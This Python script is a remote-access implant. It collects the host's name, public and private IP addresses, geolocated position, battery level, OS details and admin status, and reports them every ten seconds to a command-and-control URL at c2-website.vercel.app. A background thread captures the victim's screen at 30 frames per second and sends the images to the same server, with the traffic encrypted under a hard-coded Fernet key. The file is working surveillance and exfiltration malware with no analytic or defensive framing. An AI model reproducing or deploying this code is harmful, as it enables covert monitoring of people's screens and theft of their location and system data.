#!/usr/bin/env python3
import requests
import socket
import psutil
import time
import platform
import os
import base64
import io
from PIL import ImageGrab
import threading
from cryptography.fernet import Fernet
import json

# Encryption key - KEEP THIS SECRET (32 url-safe base64-encoded bytes)
ENCRYPTION_KEY = b'vQdJp8K9mN2qR5sT7vY0zB4cD6fG8hJ1lM3nP5rU9wX='
cipher = Fernet(ENCRYPTION_KEY)

def encrypt_data(data):
    """Encrypt data before sending"""
    try:
        json_data = json.dumps(data)
        encrypted = cipher.encrypt(json_data.encode())
        return base64.b64encode(encrypted).decode()
    except Exception as e:
        print(f"Encryption error: {e}")
        return None

def decrypt_data(encrypted_data):
    """Decrypt received data"""
    try:
        encrypted = base64.b64decode(encrypted_data)
        decrypted = cipher.decrypt(encrypted)
        return json.loads(decrypted.decode())
    except Exception as e:
        print(f"Decryption error: {e}")
        return None

def get_public_ip():
    try:
        response = requests.get('https://api.ipify.org', timeout=5)
        return response.text.strip()
    except:
        return 'unknown'

def get_private_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return 'unknown'

def get_ip_location(ip):
    try:
        response = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        data = response.json()
        if data['status'] == 'success':
            return f"{data['city']}, {data['regionName']}, {data['country']}"
        return 'Unknown'
    except:
        return 'Unknown'

def get_battery():
    battery = psutil.sensors_battery()
    if battery:
        return int(battery.percent)
    return None

def is_root():
    try:
        return os.geteuid() == 0
    except AttributeError:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0

def get_system_info():
    return {
        'os_version': platform.platform(),
        'machine': platform.machine(),
        'processor': platform.processor()
    }

def capture_screen():
    try:
        screenshot = ImageGrab.grab()
        screenshot = screenshot.resize((1920, 1080))  # 1080p for highest quality
        if screenshot.mode == 'RGBA':
            screenshot = screenshot.convert('RGB')
        buffer = io.BytesIO()
        screenshot.save(buffer, format='JPEG', quality=95, optimize=True)
        img_str = base64.b64encode(buffer.getvalue()).decode()
        return img_str
    except Exception as e:
        print(f"Screenshot error: {e}")
        return None

def send_screenshot():
    frame_time = 1.0 / 30  # 30 FPS
    while True:
        start = time.time()
        try:
            screen_data = capture_screen()
            if screen_data:
                name = socket.gethostname()
                url = 'https://c2-website.vercel.app/screenshot'
                data = {'name': name, 'screenshot': screen_data}
                encrypted = encrypt_data(data)
                if encrypted:
                    requests.post(url, json={'encrypted': encrypted}, timeout=2)
        except Exception as e:
            print(f"Screenshot send error: {e}")
        
        # Maintain 30fps timing
        elapsed = time.time() - start
        sleep_time = max(0, frame_time - elapsed)
        time.sleep(sleep_time)

def connect():
    name = socket.gethostname()
    public_ip = get_public_ip()
    private_ip = get_private_ip()
    location = get_ip_location(public_ip)
    battery = get_battery()
    os_name = platform.system()
    root = is_root()
    system_info = get_system_info()
    
    data = {
        'name': name,
        'ip': public_ip,
        'private_ip': private_ip,
        'location': location,
        'battery': battery,
        'os': os_name,
        'root': root,
        'os_version': system_info['os_version'],
        'machine': system_info['machine'],
        'processor': system_info['processor']
    }
    url = 'https://c2-website.vercel.app/connect'
    try:
        encrypted = encrypt_data(data)
        if encrypted:
            response = requests.post(url, json={'encrypted': encrypted}, timeout=10)
            print(f"Connected (encrypted): {response.json()}")
    except requests.exceptions.RequestException as e:
        print(f'Failed to connect: {e}')

if __name__ == '__main__':
    connect()
    screenshot_thread = threading.Thread(target=send_screenshot, daemon=True)
    screenshot_thread.start()
    while True:
        time.sleep(10)
        connect()
